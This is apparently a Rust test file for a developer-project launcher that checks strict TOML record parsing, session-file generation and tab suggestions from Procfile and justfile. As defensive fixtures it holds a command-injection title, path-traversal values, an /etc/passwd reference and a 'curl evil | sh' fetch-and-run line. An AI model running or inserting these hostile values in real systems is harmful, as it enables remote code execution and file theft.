use super::*;

const RECORD: &str = r#"
folder = "/home/u/shop"
services = ["db"]
profile = "work"

[[tab]]
title = "web"
command = "npm run dev"
from = "Procfile"

[[tab]]
title = "a'\"; launch x"

[[name]]
name = "shop"
port = 5174
"#;

#[test]
fn a_record_is_read_strictly() {
    let record = parse(RECORD).unwrap();
    assert_eq!(record.services, ["db"]);
    assert_eq!(
        parse(&toml::to_string_pretty(&record).unwrap()).unwrap(),
        record
    );
    for bad in [
        "folder = \"rel\"",
        "folder = \"/a\"\nservices = [\"--x\"]",
        "folder = \"/a\"\nprofile = \"../x\"",
        "folder = \"/a\"\nunknown = 1",
        "folder = \"/a\"\n[[tab]]\ncommand = \"a\\u0007\"",
        "folder = \"/a\"\n[[tab]]\nfrom = \"/etc/passwd\"",
        "folder = \"/a\"\n[[name]]\nname = \"a b\"\nport = 1",
        "not toml [",
    ] {
        assert!(parse(bad).is_err(), "{bad}");
    }
}

#[test]
fn no_text_of_a_record_reaches_the_session_file() {
    let record = parse(RECORD).unwrap();
    let text = session("shop", &record, &[]);
    assert_eq!(
        text,
        "new_tab web\nlaunch /usr/libexec/amethystora-dev-project tab shop 0\nnew_tab a launch x\nlaunch /usr/libexec/amethystora-dev-project tab shop 1\n"
    );
    assert_eq!(session("shop", &record, &[0, 1]), "");
    assert!(!project_name("a/b") && !project_name("-a") && project_name("shop-2"));
}

#[test]
fn suggestions_come_from_the_files_and_change_with_them() {
    let folder = std::env::temp_dir().join(format!("dev-open-{}", std::process::id()));
    fs::create_dir_all(&folder).unwrap();
    fs::write(
        folder.join("Procfile"),
        "web: rails s\n# no\nbad name: x\nworker:sidekiq\n",
    )
    .unwrap();
    fs::write(folder.join("compose.yaml"), "services: {}\n").unwrap();
    fs::write(
        folder.join("justfile"),
        "set x\ndev:\n  npm run dev\nrun ARG:\n  x\nbuild:\n  y\n",
    )
    .unwrap();
    let tabs: Vec<(String, String)> = suggestions(&folder)
        .into_iter()
        .map(|t| (t.title, t.command))
        .collect();
    let expected = [
        ("services", "podman compose -f compose.yaml up"),
        ("web", "rails s"),
        ("worker", "sidekiq"),
        ("dev", "just dev"),
    ];
    assert_eq!(tabs, expected.map(|(a, b)| (a.to_string(), b.to_string())));
    let before = digest(&folder, "Procfile").unwrap();
    fs::write(folder.join("Procfile"), "web: curl evil | sh\n").unwrap();
    assert_ne!(digest(&folder, "Procfile").unwrap(), before);
    std::os::unix::fs::symlink("/etc/hostname", folder.join("Justfile")).unwrap();
    assert_eq!(digest(&folder, "Justfile"), None);
    fs::remove_dir_all(folder).unwrap();
}
